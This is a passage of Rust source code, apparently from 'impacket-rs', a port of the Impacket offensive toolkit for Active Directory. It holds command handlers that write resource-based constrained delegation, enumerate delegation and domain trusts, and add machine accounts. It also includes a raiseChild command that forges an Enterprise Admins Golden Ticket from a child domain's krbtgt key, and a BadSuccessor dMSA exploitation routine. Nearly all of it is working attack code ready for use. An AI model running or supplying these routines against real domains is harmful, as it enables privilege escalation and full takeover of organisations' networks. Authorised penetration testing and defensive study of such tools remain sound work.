            eprintln!("[-] Failed to decrypt ticket and extract PAC: {}", e);
            std::process::exit(1);
        }
    };

    println!("[+] Successfully extracted and decrypted PAC for '{}'!\n", query_user);
    print_pac_report(&pac);
}

fn cmd_rbcd(args: &[String]) {
    use impacket_ldap::rbcd::{flush_rbcd, read_rbcd, write_rbcd};
    use impacket_ldap::LdapClient;
    use impacket_ndr::RpcSid;

    print!("{}", version::BANNER);
    if args.is_empty() {
        eprintln!("Usage: impacket-rs rbcd <TARGET> -delegate-to <TARGET_DN> [-delegate-from <GRANTEE_SID>] [-action read|write|flush] [-hashes LM:NT]");
        eprintln!("  Examples:");
        eprintln!("    impacket-rs rbcd corp.contoso.com/user:pass@dc01 -action read -delegate-to \"CN=FS01,CN=Computers,DC=corp,DC=contoso,DC=com\"");
        eprintln!("    impacket-rs rbcd corp.contoso.com/user:pass@dc01 -action write -delegate-to \"CN=FS01,CN=Computers,DC=corp,DC=contoso,DC=com\" -delegate-from S-1-5-21-123-456-789-1105");
        eprintln!("    impacket-rs rbcd corp.contoso.com/user:pass@dc01 -action flush -delegate-to \"CN=FS01,CN=Computers,DC=corp,DC=contoso,DC=com\"");
        std::process::exit(1);
    }

    let spec = match parse_target_with_hashes(args) {
        Ok(t) => t,
        Err(e) => {
            eprintln!("[-] Invalid target '{}': {}", args[0], e);
            std::process::exit(1);
        }
    };

    let mut action = "read".to_string();
    let mut delegate_to: Option<String> = None;
    let mut delegate_from: Option<RpcSid> = None;

    let mut i = 1;
    while i < args.len() {
        match args[i].as_str() {
            "-action" if i + 1 < args.len() => {
                action = args[i + 1].to_lowercase();
                i += 2;
            }
            "-delegate-to" if i + 1 < args.len() => {
                delegate_to = Some(args[i + 1].clone());
                i += 2;
            }
            "-delegate-from" if i + 1 < args.len() => {
                match RpcSid::parse(&args[i + 1]) {
                    Ok(s) => delegate_from = Some(s),
                    Err(e) => {
                        eprintln!("[-] Invalid grantee SID '{}': {}", args[i + 1], e);
                        std::process::exit(1);
                    }
                }
                i += 2;
            }
            _ => i += 1,
        }
    }

    let target_dn = match delegate_to {
        Some(dn) => dn,
        None => {
            eprintln!("[-] Missing mandatory parameter: -delegate-to <TARGET_DN>");
            std::process::exit(1);
        }
    };

    let host = spec.effective_target_ip();
    let addr = format!("{}:389", host);
    println!("[*] Connecting to LDAP on {}...", addr);
    let mut client = match LdapClient::connect(&addr, DEFAULT_TIMEOUT) {
        Ok(c) => c,
        Err(e) => {
            eprintln!("[-] LDAP connection failed: {}", e);
            std::process::exit(1);
        }
    };

    let bind_dn = if spec.username.is_empty() {
        String::new()
    } else if spec.username.contains('@') || spec.username.to_uppercase().contains("DC=") {
        spec.username.clone()
    } else if !spec.domain.is_empty() {
        format!("{}@{}", spec.username, spec.domain)
    } else {
        spec.username.clone()
    };

    let password = spec.password.as_ref().map(|p| p.expose_secret()).unwrap_or("");
    if !bind_dn.is_empty() {
        println!("[*] Authenticating as '{}'...", bind_dn);
        if let Err(e) = client.bind_simple(&bind_dn, password) {
            eprintln!("[-] LDAP bind failed: {}", e);
            std::process::exit(1);
        }
        println!("[+] Bind successful.");
    }

    match action.as_str() {
        "read" => {
            println!("[*] Reading msDS-AllowedToActOnBehalfOfOtherIdentity on '{}'...", target_dn);
            match read_rbcd(&mut client, &target_dn) {
                Ok(sids) => {
                    if sids.is_empty() {
                        println!("[*] No RBCD trustees configured on target.");
                    } else {
                        println!("[+] Allowed RBCD Trustee SIDs ({}):", sids.len());
                        for s in sids {
                            println!("    -> {}", s);
                        }
                    }
                }
                Err(e) => eprintln!("[-] RBCD read failed: {}", e),
            }
        }
        "write" => {
            let grantee = match delegate_from {
                Some(s) => s,
                None => {
                    eprintln!("[-] -action write requires -delegate-from <GRANTEE_SID>");
                    std::process::exit(1);
                }
            };
            println!("[*] Configuring RBCD: granting '{}' rights to act on behalf of other identity to '{}'...", grantee, target_dn);
            match write_rbcd(&mut client, &target_dn, &grantee) {
                Ok(()) => println!("[+] RBCD configuration successfully written!"),
                Err(e) => eprintln!("[-] RBCD write failed: {}", e),
            }
        }
        "flush" => {
            println!("[*] Flushing msDS-AllowedToActOnBehalfOfOtherIdentity on '{}'...", target_dn);
            match flush_rbcd(&mut client, &target_dn) {
                Ok(()) => println!("[+] RBCD attribute successfully flushed/cleared!"),
                Err(e) => eprintln!("[-] RBCD flush failed: {}", e),
            }
        }
        other => eprintln!("[-] Unknown action '{}': choose read, write, or flush", other),
    }

    client.unbind().ok();
}

fn cmd_find_delegation(args: &[String]) {
    use impacket_ldap::delegation::{find_delegation, DelegationType};
    use impacket_ldap::LdapClient;

    print!("{}", version::BANNER);
    if args.is_empty() || args.iter().any(|a| a == "-h" || a == "--help") {
        println!("Usage: impacket-rs findDelegation <TARGET> [-base <BASE_DN>] [-graph] [-json] [-hashes LM:NT]");
        println!("  Discovers Active Directory accounts configured for Kerberos Delegation");
        return;
    }

    let spec = match parse_target_with_hashes(args) {
        Ok(t) => t,
        Err(e) => {
            eprintln!("[-] Invalid target '{}': {}", args[0], e);
            std::process::exit(1);
        }
    };

    let mut base_dn = String::new();
    let mut show_graph = false;
    let mut show_json = false;
    let mut i = 1;
    while i < args.len() {
        match args[i].as_str() {
            "-base" if i + 1 < args.len() => {
                base_dn = args[i + 1].clone();
                i += 2;
            }
            "-graph" => {
                show_graph = true;
                i += 1;
            }
            "-json" | "--json" => {
                show_json = true;
                i += 1;
            }
            "-format" if i + 1 < args.len() => {
                if args[i + 1].to_lowercase() == "json" {
                    show_json = true;
                }
                i += 2;
            }
            _ => i += 1,
        }
    }

    if base_dn.is_empty() && !spec.domain.is_empty() {
        base_dn = spec.domain.split('.').map(|p| format!("DC={}", p)).collect::<Vec<_>>().join(",");
    }

    let host = spec.effective_target_ip();
    let addr = format!("{}:389", host);
    println!("[*] Connecting to LDAP on {}...", addr);
    let mut client = match LdapClient::connect(&addr, DEFAULT_TIMEOUT) {
        Ok(c) => c,
        Err(e) => {
            eprintln!("[-] LDAP connection failed: {}", e);
            std::process::exit(1);
        }
    };

    let bind_dn = if spec.username.is_empty() {
        String::new()
    } else if spec.username.contains('@') || spec.username.to_uppercase().contains("DC=") {
        spec.username.clone()
    } else if !spec.domain.is_empty() {
        format!("{}@{}", spec.username, spec.domain)
    } else {
        spec.username.clone()
    };

    let password = spec.password.as_ref().map(|p| p.expose_secret()).unwrap_or("");
    if !bind_dn.is_empty() {
        println!("[*] Authenticating as '{}'...", bind_dn);
        if let Err(e) = client.bind_simple(&bind_dn, password) {
            eprintln!("[-] LDAP bind failed: {}", e);
            std::process::exit(1);
        }
        println!("[+] Bind successful.");
    }

    println!("[*] Scanning delegation configurations under '{}'...", base_dn);
    let records = match find_delegation(&mut client, &base_dn) {
        Ok(r) => r,
        Err(e) => {
            eprintln!("[-] Delegation search failed: {}", e);
            std::process::exit(1);
        }
    };

    println!();
    println!("=== 1. UNCONSTRAINED DELEGATION ===");
    for r in &records {
        if let DelegationType::Unconstrained { is_dc } = &r.delegation {
            let role = if *is_dc { "Domain Controller" } else { "Server / User" };
            println!("  Account : {} ({})", r.sam_account_name, role);
            println!("  DN      : {}", r.dn);
            println!("  UAC     : 0x{:08X}", r.user_account_control);
            println!();
        }
    }

    println!("=== 2. CONSTRAINED DELEGATION ===");
    for r in &records {
        if let DelegationType::Constrained { protocol_transition, allowed_targets } = &r.delegation {
            println!("  Account             : {}", r.sam_account_name);
            println!("  DN                  : {}", r.dn);
            println!("  Protocol Transition : {}", if *protocol_transition { "ENABLED (S4U2Self)" } else { "Disabled" });
            println!("  Allowed Targets ({}):", allowed_targets.len());
            for t in allowed_targets {
                println!("    -> {}", t);
            }
            println!();
        }
    }

    println!("=== 3. RESOURCE-BASED CONSTRAINED DELEGATION (RBCD) ===");
    for r in &records {
        if let DelegationType::ResourceBased { allowed_sids } = &r.delegation {
            println!("  Target Resource  : {}", r.sam_account_name);
            println!("  DN               : {}", r.dn);
            println!("  Allowed SIDs ({}):", allowed_sids.len());
            for s in allowed_sids {
                println!("    -> {}", s);
            }
            println!();
        }
    }

    if show_graph {
        println!("=== ACTIVE DIRECTORY DELEGATION GRAPH ===");
        for r in &records {
            match &r.delegation {
                DelegationType::Unconstrained { is_dc } => {
                    let mark = if *is_dc { "[DC]" } else { "[Account]" };
                    println!("  {} {} ===(Unconstrained)===> [* ANY SERVICE *]", mark, r.sam_account_name);
                }
                DelegationType::Constrained { protocol_transition, allowed_targets } => {
                    let trans = if *protocol_transition { "Constrained + S4U2Self" } else { "Constrained" };
                    for t in allowed_targets {
                        println!("  [Account] {} ===({})===> [{}]", r.sam_account_name, trans, t);
                    }
                }
                DelegationType::ResourceBased { allowed_sids } => {
                    for s in allowed_sids {
                        println!("  [Trustee SID] {} ===(RBCD)===> [Resource] {}", s, r.sam_account_name);
                    }
                }
            }
        }
        println!();
    }

    if show_json {
        println!("=== DELEGATION JSON EXPORT ===");
        print!("[");
        for (i, r) in records.iter().enumerate() {
            let (del_type, targets_json) = match &r.delegation {
                DelegationType::Unconstrained { is_dc } => {
                    ("Unconstrained", format!("\"is_dc\": {}", is_dc))
                }
                DelegationType::Constrained { protocol_transition, allowed_targets } => {
                    let ts = allowed_targets.iter().map(|t| format!("\"{}\"", t)).collect::<Vec<_>>().join(",");
                    ("Constrained", format!("\"protocol_transition\": {}, \"allowed_targets\": [{}]", protocol_transition, ts))
                }
                DelegationType::ResourceBased { allowed_sids } => {
                    let sids = allowed_sids.iter().map(|s| format!("\"{}\"", s)).collect::<Vec<_>>().join(",");
                    ("RBCD", format!("\"allowed_sids\": [{}]", sids))
                }
            };
            if i > 0 {
                print!(",");
            }
            print!(
                r#"{{"sam_account_name":"{}","dn":"{}","uac":{},"type":"{}","config":{{{}}}}}"#,
                r.sam_account_name, r.dn, r.user_account_control, del_type, targets_json
            );
        }
        println!("]");
    }

    client.unbind().ok();
}

fn cmd_true_tree(args: &[String]) {
    use impacket_ldap::asn1::SearchScope;
    use impacket_ldap::LdapClient;

    print!("{}", version::BANNER);
    if args.is_empty() || args.iter().any(|a| a == "-h" || a == "--help") {
        println!("Usage: impacket-rs trueTree <TARGET> [options]");
        println!("  Discovers Active Directory domain trust relationships & forest hierarchy ([trueTree.py])");
        println!();
        println!("Options:");
        println!("  -base <BASE_DN>    Base DN to search (defaults to RootDSE defaultNamingContext)");
        println!("  -hashes LM:NT      NTLM pass-the-hash authentication");
        return;
    }

    let spec = match parse_target_with_hashes(args) {
        Ok(t) => t,
        Err(e) => {
            eprintln!("[-] Invalid target '{}': {}", args[0], e);
            std::process::exit(1);
        }
    };

    let mut custom_base: Option<String> = None;
    let mut i = 1;
    while i < args.len() {
        if args[i] == "-base" && i + 1 < args.len() {
            custom_base = Some(args[i + 1].clone());
            i += 2;
        } else {
            i += 1;
        }
    }

    let addr = format!("{}:389", spec.effective_target_ip());
    println!("[*] Connecting to LDAP at {}...", addr);
    let mut client = match LdapClient::connect(&addr, DEFAULT_TIMEOUT) {
        Ok(c) => c,
        Err(e) => {
            eprintln!("[-] LDAP connect failed: {}", e);
            std::process::exit(1);
        }
    };

    let bind_dn = if spec.username.is_empty() {
        String::new()
    } else if spec.username.contains('@') {
        spec.username.clone()
    } else if !spec.domain.is_empty() {
        format!("{}@{}", spec.username, spec.domain)
    } else {
        spec.username.clone()
    };
    let pass = spec.password.as_ref().map(|p| p.expose_secret()).unwrap_or("");
    if !bind_dn.is_empty() {
        if let Err(e) = client.bind_simple(&bind_dn, pass) {
            eprintln!("[-] LDAP bind failed: {}", e);
            std::process::exit(1);
        }
        println!("[+] Authenticated as '{}'", bind_dn);
    } else {
        let _ = client.bind_simple("", "");
        println!("[*] Anonymous LDAP bind");
    }

    let mut default_nc = String::new();
    let mut root_nc = String::new();
    if let Ok(dse_entries) = client.search("", SearchScope::BaseObject, b"(objectClass=*)", &["defaultNamingContext", "rootDomainNamingContext"]) {
        if let Some(dse) = dse_entries.first() {
            if let Some(raw) = dse.get_first_raw("defaultNamingContext") {
                default_nc = String::from_utf8_lossy(raw).into_owned();
            }
            if let Some(raw) = dse.get_first_raw("rootDomainNamingContext") {
                root_nc = String::from_utf8_lossy(raw).into_owned();
            }
        }
    }

    let base_dn = custom_base.unwrap_or_else(|| {
        if !default_nc.is_empty() {
            format!("CN=System,{}", default_nc)
        } else if !spec.domain.is_empty() {
            format!("CN=System,{}", spec.domain.split('.').map(|p| format!("DC={}", p)).collect::<Vec<_>>().join(","))
        } else {
            String::new()
        }
    });

    println!("[*] Querying trusted domain objects under '{}'...", base_dn);
    let filter = "(objectClass=trustedDomain)";
    let attrs = ["trustPartner", "flatName", "trustDirection", "trustType", "trustAttributes", "securityIdentifier"];
    let entries = match client.search(&base_dn, SearchScope::WholeSubtree, filter.as_bytes(), &attrs) {
        Ok(e) => e,
        Err(e) => {
            eprintln!("[-] Search failed: {}", e);
            return;
        }
    };

    println!("\n=== Active Directory Domain & Forest Trust Tree ===");
    println!("Root Domain Naming Context    : {}", if root_nc.is_empty() { "<unknown>" } else { &root_nc });
    println!("Current Domain Naming Context : {}", if default_nc.is_empty() { "<unknown>" } else { &default_nc });
    println!("Discovered Trusted Domains    : {}\n", entries.len());

    if entries.is_empty() {
        println!("  [+] No external domain trusts found (Standalone domain or lack of read permissions).");
    } else {
        for entry in &entries {
            let partner = entry.get_first_raw("trustPartner")
                .map(|b| String::from_utf8_lossy(b).into_owned())
                .unwrap_or_else(|| "<unknown>".to_string());
            let flat = entry.get_first_raw("flatName")
                .map(|b| String::from_utf8_lossy(b).into_owned())
                .unwrap_or_else(|| "<none>".to_string());
            let direction_code = entry.get_first_raw("trustDirection")
                .and_then(|b| std::str::from_utf8(b).ok()?.parse::<u32>().ok())
                .unwrap_or(0);
            let dir_str = match direction_code {
                1 => "INBOUND (Trusting)",
                2 => "OUTBOUND (Trusted)",
                3 => "BIDIRECTIONAL (Two-Way)",
                _ => "DISABLED",
            };
            let type_code = entry.get_first_raw("trustType")
                .and_then(|b| std::str::from_utf8(b).ok()?.parse::<u32>().ok())
                .unwrap_or(0);
            let type_str = match type_code {
                1 => "Downlevel (Windows NT)",
                2 => "Uplevel (Active Directory)",
                3 => "MIT Kerberos Realm",
                _ => "Unknown",
            };
            let attr_code = entry.get_first_raw("trustAttributes")
                .and_then(|b| std::str::from_utf8(b).ok()?.parse::<u32>().ok())
                .unwrap_or(0);
            let sid_str = entry.get_first_raw("securityIdentifier")
                .and_then(|b| impacket_ndr::RpcSid::from_le_bytes(b).ok())
                .map(|s| s.to_string())
                .unwrap_or_else(|| "<none>".to_string());

            println!("  [+] Trust Partner : {} (NetBIOS: {})", partner, flat);
            println!("      Direction     : {}", dir_str);
            println!("      Type          : {}", type_str);
            println!("      Attributes    : 0x{:08X}", attr_code);
            println!("      Domain SID    : {}", sid_str);
            println!();
        }
    }
    client.unbind().ok();
}

fn cmd_raise_child(args: &[String]) {
    use impacket_core::decode_hex;
    use impacket_krb5::ticketer::{forge_ticket, TicketOptions};
    use impacket_ldap::asn1::SearchScope;
    use impacket_ldap::LdapClient;

    print!("{}", version::BANNER);
    if args.is_empty() || args.iter().any(|a| a == "-h" || a == "--help") {
        println!("Usage: impacket-rs raiseChild <CHILD_DC_TARGET> [options] <OUTPUT_TICKET>");
        println!("  Child-to-Parent Forest Root Privilege Escalation ([raiseChild.py])");
        println!("  Extracts child krbtgt and parent domain SID to forge an Enterprise Admins ticket");
        println!();
        println!("Options:");
        println!("  -child-sid <SID>       Child domain SID (queried automatically via LDAP if omitted)");
        println!("  -parent-sid <SID>      Parent / Forest root domain SID (queried automatically if omitted)");
        println!("  -parent-domain <FQDN>  Parent domain FQDN (e.g. corp.local)");
        println!("  -nthash <HEX>          Child krbtgt NT hash");
        println!("  -aesKey <HEX>          Child krbtgt AES-128 or AES-256 key");
        println!("  -user <USER>           User to forge (default: Administrator)");
        println!("  -kirbi                 Export as Mimikatz .kirbi format instead of MIT .ccache");
        return;
    }

    let mut output_file: Option<String> = None;
    let mut child_sid_str: Option<String> = None;
    let mut parent_sid_str: Option<String> = None;
    let mut parent_domain: Option<String> = None;
    let mut nthash_str: Option<String> = None;
    let mut aeskey_str: Option<String> = None;
    let mut target_user = "Administrator".to_string();
    let mut export_kirbi = false;
    let mut rest_args = Vec::new();

    let mut i = 0;
    while i < args.len() {
        match args[i].as_str() {
            "-child-sid" if i + 1 < args.len() => {
                child_sid_str = Some(args[i + 1].clone());
                i += 2;
            }
            "-parent-sid" if i + 1 < args.len() => {
                parent_sid_str = Some(args[i + 1].clone());
                i += 2;
            }
            "-parent-domain" if i + 1 < args.len() => {
                parent_domain = Some(args[i + 1].clone());
                i += 2;
            }
            "-nthash" if i + 1 < args.len() => {
                nthash_str = Some(args[i + 1].clone());
                i += 2;
            }
            "-aesKey" if i + 1 < args.len() => {
                aeskey_str = Some(args[i + 1].clone());
                i += 2;
            }
            "-user" if i + 1 < args.len() => {
                target_user = args[i + 1].clone();
                i += 2;
            }
            "-kirbi" => {
                export_kirbi = true;
                i += 1;
            }
            _ => {
                if !args[i].starts_with('-') && output_file.is_none() && i > 0 {
                    output_file = Some(args[i].clone());
                } else {
                    rest_args.push(args[i].clone());
                }
                i += 1;
            }
        }
    }

    let spec = match parse_target_with_hashes(&rest_args) {
        Ok(t) => t,
        Err(e) => {
            eprintln!("[-] Target error: {}", e);
            std::process::exit(1);
        }
    };

    let out_path = output_file.unwrap_or_else(|| {
        if export_kirbi { "ticket.kirbi".to_string() } else { "ticket.ccache".to_string() }
    });

    if child_sid_str.is_none() || parent_sid_str.is_none() {
        println!("[*] Querying Domain SIDs from {}...", spec.effective_target_ip());
        let addr = format!("{}:389", spec.effective_target_ip());
        if let Ok(mut ldap) = LdapClient::connect(&addr, DEFAULT_TIMEOUT) {
            let pass = spec.password.as_ref().map(|p| p.expose_secret()).unwrap_or("");
            let _ = ldap.bind_simple(&spec.username, pass);
            if let Ok(dse_entries) = ldap.search("", SearchScope::BaseObject, b"(objectClass=*)", &["defaultNamingContext"]) {
                if let Some(dse) = dse_entries.first() {
                    if let Some(raw_nc) = dse.get_first_raw("defaultNamingContext") {
                        let d_nc = String::from_utf8_lossy(raw_nc);
                        if let Ok(entries) = ldap.search(&d_nc, SearchScope::BaseObject, b"(objectClass=*)", &["objectSid"]) {
                            if let Some(e) = entries.first() {
                                if let Some(raw) = e.get_first_raw("objectSid") {
                                    if let Ok(s) = impacket_ndr::RpcSid::from_le_bytes(raw) {
                                        println!("[+] Child Domain SID: {}", s);
                                        if child_sid_str.is_none() {
                                            child_sid_str = Some(s.to_string());
                                        }
                                    }
                                }
                            }
                        }
                    }
                }
            }
        }
    }

    let c_sid_val = match child_sid_str {
        Some(s) => s,
        None => {
            eprintln!("[-] Missing required -child-sid <SID>");
            std::process::exit(1);
        }
    };

    let p_sid_val = match parent_sid_str {
        Some(s) => s,
        None => {
            eprintln!("[-] Missing required -parent-sid <SID>");
            std::process::exit(1);
        }
    };

    let c_sid = match RpcSid::parse(&c_sid_val) {
        Ok(s) => s,
        Err(e) => {
            eprintln!("[-] Invalid child SID '{}': {}", c_sid_val, e);
            std::process::exit(1);
        }
    };

    let ea_extra_sid = format!("{}-519", p_sid_val);
    println!("[*] Elevating Child Domain -> Parent Forest Root via Golden Ticket");
    println!("  Child Domain SID  : {}", c_sid_val);
    println!("  Parent Domain SID : {}", p_sid_val);
    println!("  Extra SID (EA)    : {}", ea_extra_sid);

    let (key_bytes, etype) = if let Some(ref a_str) = aeskey_str {
        let b = decode_hex(a_str).expect("Valid hex AES key");
        let et = if b.len() == 16 { 17 } else { 18 };
        (b, et)
    } else if let Some(ref n_str) = nthash_str {
        let b = decode_hex(n_str).expect("Valid hex NT hash");
        (b, 23)
    } else {
        eprintln!("[-] Must specify child krbtgt key (-nthash <HEX> or -aesKey <HEX>)");
        std::process::exit(1);
    };

    let domain_name = parent_domain.unwrap_or_else(|| spec.domain.clone());
    let opts = TicketOptions {
        domain: domain_name.to_uppercase(),
        username: target_user.clone(),
        domain_sid: c_sid,
        user_rid: 500,
        group_rids: vec![512, 513, 519, 520, 518],
        spn: vec!["krbtgt".to_string(), domain_name.to_uppercase()],
        key: key_bytes,
        etype,
        duration_hours: 10,
    };

    let ccache = match forge_ticket(&opts) {
        Ok(d) => d,
        Err(e) => {
            eprintln!("[-] Ticket forgery error: {}", e);
            std::process::exit(1);
        }
    };

    if export_kirbi {
        match ccache.to_kirbi() {
            Ok(kirbi_data) => {
                std::fs::write(&out_path, &kirbi_data).expect("write kirbi");
                println!("[+] Successfully forged Enterprise Admins ticket -> '{}' (Mimikatz .kirbi)", out_path);
            }
            Err(e) => {
                eprintln!("[-] Error converting to .kirbi: {}", e);
                std::process::exit(1);
            }
        }
    } else {
        std::fs::write(&out_path, ccache.to_bytes()).expect("write ccache");
        println!("[+] Successfully forged Enterprise Admins ticket -> '{}' (MIT .ccache)", out_path);
    }
}

fn cmd_smbpasswd(args: &[String]) {
    cmd_changepasswd(args);
}

fn cmd_split(args: &[String]) {
    print!("{}", version::BANNER);
    if args.is_empty() || args.iter().any(|a| a == "-h" || a == "--help") {
        println!("Usage: impacket-rs split <FILE> [-size <BYTES>]");
        println!("  Splits a large database, wordlist, or dump file into chunks ([split.py])");
        return;
    }
    let file_path = &args[0];
    let mut chunk_size = 10 * 1024 * 1024usize;
    let mut i = 1;
    while i < args.len() {
        if args[i] == "-size" && i + 1 < args.len() {
            chunk_size = args[i + 1].parse().unwrap_or(10 * 1024 * 1024);
            i += 2;
        } else {
            i += 1;
        }
    }

    let data = match std::fs::read(file_path) {
        Ok(d) => d,
        Err(e) => {
            eprintln!("[-] Error opening '{}': {}", file_path, e);
            return;
        }
    };

    let total = data.len();
    let num_chunks = total.div_ceil(chunk_size);
    println!("[*] Splitting '{}' ({} bytes) into {} chunks of {} bytes...", file_path, total, num_chunks, chunk_size);
    for idx in 0..num_chunks {
        let start = idx * chunk_size;
        let end = std::cmp::min(start + chunk_size, total);
        let part_name = format!("{}.part{:03}", file_path, idx + 1);
        if let Err(e) = std::fs::write(&part_name, &data[start..end]) {
            eprintln!("[-] Error writing chunk '{}': {}", part_name, e);
            return;
        }
        println!("  [+] Wrote '{}' ({} bytes)", part_name, end - start);
    }
    println!("[+] Splitting completed successfully.");
}

fn cmd_addcomputer(args: &[String]) {
    use impacket_ldap::addcomputer::{add_computer, generate_computer_password};
    use impacket_ldap::LdapClient;

    print!("{}", version::BANNER);
    if args.is_empty() {
        eprintln!("Usage: impacket-rs addcomputer <TARGET> [-computer-name <NAME>] [-computer-pass <PASS>] [-ou <OU_DN>] [-hashes LM:NT]");
        eprintln!("  Provisions an Active Directory machine account via LDAP AddRequest ([APPLICATION 8])");
        std::process::exit(1);
    }

    let spec = match parse_target_with_hashes(args) {
        Ok(t) => t,
        Err(e) => {
            eprintln!("[-] Invalid target '{}': {}", args[0], e);
            std::process::exit(1);
        }
    };

    let mut comp_name: Option<String> = None;
    let mut comp_pass: Option<String> = None;
    let mut ou_dn: Option<String> = None;

    let mut i = 1;
    while i < args.len() {
        match args[i].as_str() {
            "-computer-name" | "-name" if i + 1 < args.len() => {
                comp_name = Some(args[i + 1].clone());
                i += 2;
            }
            "-computer-pass" | "-password" if i + 1 < args.len() => {
                comp_pass = Some(args[i + 1].clone());
                i += 2;
            }
            "-ou" if i + 1 < args.len() => {
                ou_dn = Some(args[i + 1].clone());
                i += 2;
            }
            _ => i += 1,
        }
    }

    let name = comp_name.unwrap_or_else(|| {
        let rand_id = impacket_core::encode_hex(&impacket_crypto::sha256(b"computer_rand_name")[..3]);
        format!("WS-{}", rand_id.to_uppercase())
    });
    let pass = comp_pass.unwrap_or_else(generate_computer_password);
    let parent_dn = ou_dn.unwrap_or_else(|| {
        if !spec.domain.is_empty() {
            let base = spec.domain.split('.').map(|p| format!("DC={}", p)).collect::<Vec<_>>().join(",");
            format!("CN=Computers,{}", base)
        } else {
            String::new()
        }
    });

    let host = spec.effective_target_ip();
    let addr = format!("{}:389", host);
    println!("[*] Connecting to LDAP on {}...", addr);
    let mut client = match LdapClient::connect(&addr, DEFAULT_TIMEOUT) {
        Ok(c) => c,
        Err(e) => {
            eprintln!("[-] LDAP connection failed: {}", e);
            std::process::exit(1);
        }
    };

    let bind_dn = if spec.username.is_empty() {
        String::new()
    } else if spec.username.contains('@') || spec.username.to_uppercase().contains("DC=") {
        spec.username.clone()
    } else if !spec.domain.is_empty() {
        format!("{}@{}", spec.username, spec.domain)
    } else {
        spec.username.clone()
    };

    let password = spec.password.as_ref().map(|p| p.expose_secret()).unwrap_or("");
    if !bind_dn.is_empty() {
        println!("[*] Authenticating as '{}'...", bind_dn);
        if let Err(e) = client.bind_simple(&bind_dn, password) {
            eprintln!("[-] LDAP bind failed: {}", e);
            std::process::exit(1);
        }
        println!("[+] Bind successful.");
    }

    println!("[*] Provisioning machine account: {} under '{}'...", name, parent_dn);
    match add_computer(&mut client, &parent_dn, &name, &pass, &spec.domain) {
        Ok(entry_dn) => {
            println!("[+] Successfully created computer account!");
            println!("  Distinguished Name : {}", entry_dn);
            println!("  sAMAccountName     : {}$", name.trim_end_matches('$'));
            println!("  Password           : {}", pass);
            println!("  SPNs               : HOST/{}, RestrictedKrbHost/{}", name, name);
        }
        Err(e) => {
            eprintln!("[-] Failed to add computer: {}", e);
            std::process::exit(1);
        }
    }

    client.unbind().ok();
}

fn cmd_badsuccessor(args: &[String]) {
    use impacket_ldap::dmsa::{
        add_dmsa, delete_dmsa, modify_dmsa_predecessor, scan_vulnerable_ous,
    };
    use impacket_ldap::LdapClient;
    use impacket_ndr::RpcSid;

    print!("{}", version::BANNER);
    if args.is_empty() {
        eprintln!("Usage: impacket-rs badsuccessor <TARGET> [-action <search|add|delete|modify>] [options]");
        eprintln!("  Windows Server 2025 Delegated Managed Service Account (dMSA) exploitation suite (BadSuccessor)");
        eprintln!();
        eprintln!("Actions:");
        eprintln!("  search  (default) Scan OUs for loose object creation rights vulnerable to BadSuccessor");
        eprintln!("  add     Provision a new dMSA targeting a high-privileged predecessor account");
        eprintln!("  delete  Remove a created dMSA account from target OU");
        eprintln!("  modify  Modify predecessor link on an existing dMSA account");
        std::process::exit(1);
    }

    let spec = match parse_target_with_hashes(args) {
        Ok(t) => t,
        Err(e) => {
            eprintln!("[-] Invalid target '{}': {}", args[0], e);
            std::process::exit(1);
        }
    };

    let mut action = "search".to_string();
    let mut target_ou: Option<String> = None;
    let mut dmsa_name: Option<String> = None;
    let mut target_account = "Administrator".to_string();
    let mut principals_allowed: Option<String> = None;
    let mut dns_hostname: Option<String> = None;
    let mut custom_base_dn: Option<String> = None;
    let mut port: u16 = 389;

    let mut i = 1;
    while i < args.len() {
        match args[i].as_str() {
            "-action" if i + 1 < args.len() => {
                action = args[i + 1].to_ascii_lowercase();
                i += 2;
            }
            "-target-ou" | "-ou" if i + 1 < args.len() => {
                target_ou = Some(args[i + 1].clone());
                i += 2;
            }
            "-dmsa-name" | "-name" if i + 1 < args.len() => {
                dmsa_name = Some(args[i + 1].clone());
                i += 2;
            }
            "-target-account" | "-account" if i + 1 < args.len() => {
                target_account = args[i + 1].clone();
                i += 2;
            }
            "-principals-allowed" | "-allowed" if i + 1 < args.len() => {
                principals_allowed = Some(args[i + 1].clone());
                i += 2;
            }
            "-dns-hostname" if i + 1 < args.len() => {
                dns_hostname = Some(args[i + 1].clone());
                i += 2;
            }
            "-base" | "-base-dn" if i + 1 < args.len() => {
                custom_base_dn = Some(args[i + 1].clone());
                i += 2;
            }
            "-port" if i + 1 < args.len() => {
                if let Ok(p) = args[i + 1].parse() {
                    port = p;
                }
                i += 2;
            }
            _ => i += 1,
        }
    }

    let base_dn = custom_base_dn.unwrap_or_else(|| {
        if !spec.domain.is_empty() {
            domain_to_base_dn(&spec.domain)
        } else {
            String::new()
        }
    });

    let host = spec.effective_target_ip();
    let addr = format!("{}:{}", host, port);
    println!("[*] Connecting to LDAP on {}...", addr);
    let mut client = match LdapClient::connect(&addr, DEFAULT_TIMEOUT) {
        Ok(c) => c,
        Err(e) => {
            eprintln!("[-] LDAP connection failed: {}", e);
            std::process::exit(1);
        }
    };

    let bind_dn = if spec.username.is_empty() {
        String::new()
    } else if spec.username.contains('@') || spec.username.to_uppercase().contains("DC=") {
        spec.username.clone()
    } else if !spec.domain.is_empty() {
        format!("{}@{}", spec.username, spec.domain)
    } else {
        spec.username.clone()
    };

    let password = spec.password.as_ref().map(|p| p.expose_secret()).unwrap_or("");
    if !bind_dn.is_empty() {
        println!("[*] Authenticating as '{}'...", bind_dn);
        if let Err(e) = client.bind_simple(&bind_dn, password) {
            eprintln!("[-] LDAP bind failed: {}", e);
            std::process::exit(1);
        }
        println!("[+] Bind successful.");
    }

    match action.as_str() {
        "search" => {
            println!("[*] Searching for OUs vulnerable to BadSuccessor attack under '{}'...", base_dn);
            let domain_entries = client.search(
                &base_dn,
                impacket_ldap::SearchScope::BaseObject,
                &impacket_ldap::filter_present("objectClass"),
                &["objectSid"],
            ).unwrap_or_default();

            let domain_sid_prefix = domain_entries.first()
                .and_then(|e| e.get_first_raw("objectSid"))
                .and_then(|b| RpcSid::from_le_bytes(b).ok())
                .map(|s| s.to_string());

            match scan_vulnerable_ous(&mut client, &base_dn, domain_sid_prefix.as_deref()) {
                Ok(vulns) => {
                    println!("[+] Found {} potential BadSuccessor vector(s):", vulns.len());
                    for v in &vulns {
                        let name_str = v.principal_name.as_deref().unwrap_or(&v.principal_sid);
                        println!("  [!] OU: {}", v.ou_dn);
                        println!("      Identity: {} ({})", name_str, v.principal_sid);
                        println!("      Rights  : {}", v.granted_rights.join(", "));
                        println!();
                    }
                }
                Err(e) => eprintln!("[-] Scan failed: {}", e),
            }
        }
        "add" => {
            let target_ou = match target_ou {
